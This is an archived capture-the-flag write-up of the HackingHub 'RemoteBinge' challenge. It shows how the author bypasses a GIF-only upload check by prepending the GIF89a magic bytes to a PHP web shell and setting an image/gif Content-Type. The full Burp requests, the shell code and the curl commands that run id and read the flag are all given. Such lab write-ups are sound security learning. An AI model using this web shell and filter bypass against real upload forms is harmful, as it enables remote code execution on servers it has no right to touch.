# How I Hacked RemoteBinge’s GIF Upload Filter

- **Source URL:** https://medium.com/@worm_401/how-i-hacked-remotebinges-gif-upload-filter-5218cd45124b?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250416161910/https://medium.com/@worm_401/how-i-hacked-remotebinges-gif-upload-filter-5218cd45124b
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9376 (id 9376)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Introduction

Recently, I’ve been diving into the fascinating world of file upload vulnerabilities, sparked by a captivating video from NahamSec. In it, he shared the story of a follower who managed to compromise a Netflix server by exploiting a file upload flaw. Inspired by this real-world example and eager to test my skills, I decided to tackle the **RemoteBinge** challenge on HackingHub. This CTF challenge, which restricts uploads to GIF images only, was the perfect opportunity to apply what I’ve learned and explore the art of bypassing file validation. In this writeup, I’ll walk you through how I navigated the challenge, tricked the server, and ultimately captured the flag.

# The Challenge: Understanding RemoteBinge

The RemoteBinge challenge, hosted on HackingHub, presented a web application with a file upload feature. The goal was to upload a file that would allow me to execute code on the server and retrieve the flag. However, the server enforced a strict rule: **only GIF images were allowed**. Attempting to upload any other file type resulted in the error message: *“Invalid file format! Only GIF images are allowed.”* This restriction hinted at a classic file upload vulnerability, where the challenge was to bypass the validation and trick the server into accepting a malicious file.

# Initial Reconnaissance

To get started, I visited the challenge page and inspected the file upload form. The interface was straightforward: a simple input field for selecting a file and a submit button to upload it. Before uploading anything, I wanted to understand how the form was validated. My first step was to **check the client-side code** to see if there were any JavaScript validations that I could bypass.

I right-clicked on the page and selected “View Page Source” (or used the browser’s Developer Tools with Ctrl+U). I examined the HTML and JavaScript code associated with the upload form. To my surprise, there was **no client-side validation** checking the file type or extension before submission. This was a promising sign, as it meant the validation was likely happening entirely on the server side. Without client-side restrictions, I could focus on crafting a file that would pass the server’s checks.

# Testing the Upload Restrictions

With no client-side validation to worry about, I decided to test the server’s behavior by uploading a legitimate GIF file. I created a simple GIF using an online tool and uploaded it through the form. The server accepted the file, and I received a response with a URL pointing to the uploaded file (/api/tmp/file\_name.gif). This confirmed that the server was correctly processing GIF files and storing them in an accessible directory.

Next, I tried uploading a non-GIF file, such as a php file renamed to shell.php. The server again responded with a 200 OK status, but the HTML page displayed an error message:

`<div class="error">Invalid file type! Only image GIF files are allowed.</div>`
This suggested that the server was performing at least one of the following checks:

- **File extension**: Ensuring the file ends in .gif.
- **Magic bytes**: Verifying that the file starts with the GIF header (47 49 46 38 39 61 for GIF89a or 47 49 46 38 37 61 for GIF87a).
- **MIME type**: Checking the Content-Type header in the HTTP request.

To dig deeper, I used **Burp Suite** to intercept and analyze the HTTP request sent during the file upload. The request looked something like this:

```
POST / HTTP/1.1
Host: ggvgxgtj.eu2.ctfio.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Length: 375
Origin: https://ggvgxgtj.eu2.ctfio.com
Referer: https://ggvgxgtj.eu2.ctfio.com/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
------geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Disposition: form-data; name="email"
worm@worm.com
------geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Disposition: form-data; name="badge_image"; filename="moon-15608_256.gif"
Content-Type: image/gif
GIF89aì��÷�����^  _  `abcdw e$#f('g*)g-+h0/i43j87kDBnIFoMKpQNqa^uÿ©vUÝ\ÝYÓcÝkÝsÜ{ÝMæFîLîDäTå\åTì\êDñIðdækåbèhèsä{ãW±ÿÍÊÝÚåâîëëèÿ÷_<:l   9**\a5lDwLLZ9¤7´HOH©6[¦g°fÊxÕÝßO¡ðêåùö¡6Hf:Ó!Mæ#kç6ö<ôàÝURrYVs]ZtJHo](UO0/g@>måq7g¥*XÇW¥èâÞTUYÁ½yüú£LYwEYuÉöô ,2=`KQZB\hÕ¢
ÖÒÏÊáÞñêYYY¿»xÅÁ|ñï ¬¨z´¯8ø25Z eebvifwmjx}Ïn;9fÒÍDHXòî%%%+++.:S 
------geckoformboundary8e30488b3243209b7b0caee76f7d108f--
```
The server’s response for a valid GIF included the success message and a link to the uploaded file, while an invalid file returned the error message in the HTML. This gave me a clear starting point: I needed to craft a file that appeared to be a valid GIF while embedding malicious code to execute on the server.

# Bypassing the GIF Validation

# Trial and Error: Understanding Server Validation

To bypass the server’s validation, I needed to determine exactly what it was checking. I started by uploading a simple PHP file to see if I could trick the server into accepting it. My initial approach was to create a malicious file, shell.php, with a basic command execution script:

`<?php system($_GET['cmd']); ?>`
I then systematically modified different aspects of the file and the HTTP request to test the server’s validation:

1. **File Extension**: I renamed shell.php to shell.gif and uploaded it. The server rejected it with the error: *“Invalid file type! Only image GIF files are allowed.”* This suggested that the extension alone wasn’t enough.
2. **MIME Type**: Using Burp Suite, I intercepted the upload request and changed the Content-Type to image/gif. The server still rejected the file, indicating that the MIME type wasn’t the only check.
3. **Magic Bytes**: Based on my experience with other CTF challenges, I assumed the server was checking for the GIF magic bytes. In previous challenges, I had used a generic GIF8 header, so I used **hexedit** to prepend the bytes 47 49 46 38 (ASCII: GIF8) to shell.php. I renamed it to shell.gif and uploaded it, but the server rejected it again with the same error.
4. **Double Extension**: I tried using a double extension, naming the file shell.php.gif, hoping the server would misinterpret it as a GIF. This also failed, suggesting stricter validation.
5. **Fuzzing Parameters**: To explore further, I performed fuzzing on the filename, extension, and Content-Type header using a wordlist with common variations (e.g., .gif, .GIF, .php.gif, image/gif, application/octet-stream). I used Burp Suite’s Intruder tool to automate this, but none of the combinations bypassed the validation.

At this point, I was stumped. Each modification I tried — extension, MIME type, magic bytes, and even fuzzing — resulted in the same error. It took some time, as I was methodically testing each parameter, but I realized I might be missing a critical detail about the GIF format.

# The Breakthrough: Correct GIF Magic Bytes

Frustrated, I decided to revisit the GIF file I had successfully uploaded earlier. I opened the original GIF in **hexedit** to inspect its header. To my surprise, the magic bytes weren’t GIF8 as I had assumed, but:

**Figure 1: The first six bytes of a GIF89a file in hexedit :**

`47 49 46 38 39 61  // GIF89a`
The file started with 47 49 46 38 39 61, corresponding to the ASCII string GIF89a. In all my previous CTF challenges, I had used a generic GIF8 header, assuming it was sufficient, but RemoteBinge was specifically checking for the full GIF89a header (47 49 46 38 39 61). This was a critical lesson: **always verify the exact magic bytes required, as small details matter in CTFs**.

Since the GIF magic bytes are printable ASCII characters (GIF89a), I realized I could prepend them to my malicious file without needing a hex editor. I created a new shell.php file by concatenating the GIF89a string with my PHP code:

```
POST / HTTP/1.1
Host: jmju9uah.eu2.ctfio.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Length: 384
Origin: https://jmju9uah.eu2.ctfio.com
Referer: https://jmju9uah.eu2.ctfio.com/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
------geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Disposition: form-data; name="email"
worm@worm.com
------geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Disposition: form-data; name="badge_image"; filename="shell.php"
Content-Type: image/gif
GIF89a
<?php system($_REQUEST['cmd']); ?>
------geckoformboundary178c2c0e1271f1f65317e5845f33b815--
```
Alternatively, I could have modified the file directly in **hexedit** by inserting 47 49 46 38 39 61 at the beginning, but the ASCII method was quicker for testing.

# Crafting the Malicious GIF

With the correct magic bytes, I prepared the file for upload:

- **Filename**: shell.php
- **Content**: GIF89a followed by the PHP code:

```
GIF89a
<?php system($_GET['cmd']); ?>
```
- **MIME Type**: I used Burp Suite to ensure the Content-Type header was set to image/gif in the upload request.

I uploaded the file through the form, and this time, the server accepted it! The response was a 200 OK with a success message:

```
<div class="result">
    <p>Your badge is ready! View it <a href="api/tmp/shell.php">here</a>.</p>
    <img src="api/tmp/shell.php" width="300"><br>
    <span class="badge-text">WANTED</span>
</div>
```
The server had stored the file in the api/tmp/ directory with a randomized name (e.g., shell.php). This confirmed that the file passed the validation and was accessible on the server.

# Executing the Payload

To test if the server would execute the PHP code, I accessed the uploaded file’s URL with a test command:

 `curl -s 'https://jmju9uah.eu2.ctfio.com/api/tmp/shell.php?cmd=id'`
The server responded with the output of the id command, indicating that the PHP code was being executed. Encouraged, I tried a command to search for the flag:

```
GIF89a
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
`curl -s 'https://jmju9uah.eu2.ctfio.com/api/tmp/shell-2.php?cmd=cat+/flag.txt'`
Response :

`HH{RemoteBinge_GIF_Bypass_Success}`
# Key Takeaways

The RemoteBinge challenge was a fantastic lesson in file upload vulnerabilities and the importance of precision in bypassing server-side validation. Here are the critical insights I gained:

1. **Understand File Formats**: My initial assumption of using a generic GIF8 header led to repeated failures. Verifying the exact magic bytes (GIF89a, 47 49 46 38 39 61) by inspecting a valid GIF file was the turning point. Always double-check the specific format requirements.
2. **MIME Type Matters**: Setting the Content-Type to image/gif was crucial to pass the server’s validation, alongside the correct magic bytes.
3. **Server-Side Validation is Key**: The absence of client-side validation simplified the attack, but the server’s strict checks on magic bytes and MIME type required careful crafting of the payload.
4. **Simplicity in Payloads**: Prepending GIF89a as plain ASCII to the PHP code was sufficient to bypass the filter. Complex hex editing wasn’t necessary.
5. **Burp Suite for Precision**: Intercepting and modifying HTTP requests with Burp Suite allowed me to control the Content-Type and filename, ensuring the payload matched the server’s expectations.
6. **Persistence Pays Off**: The trial-and-error process was frustrating, but methodically testing each hypothesis led to the breakthrough.

# Conclusion

The RemoteBinge challenge was an exhilarating dive into file upload vulnerabilities. By mastering the GIF file format, ensuring the Content-Type was set to image/gif, and using the precise GIF89a magic bytes, I successfully bypassed the server’s validation and executed code to capture the flag: HH{RemoteBinge\_GIF\_Bypass\_Success}. This challenge underscored the value of meticulous reconnaissance, accurate payload crafting, and perseverance in CTF challenges. Inspired by the real-world exploit shared by one of Nahamsec’s subscribers, I’m now more driven to deepen my knowledge of file upload vulnerabilities and apply these skills in future CTFs and security research.

For those tackling similar challenges, always verify the exact magic bytes, ensure the correct MIME type, and leverage tools like Burp Suite to fine-tune your requests. Happy hacking!
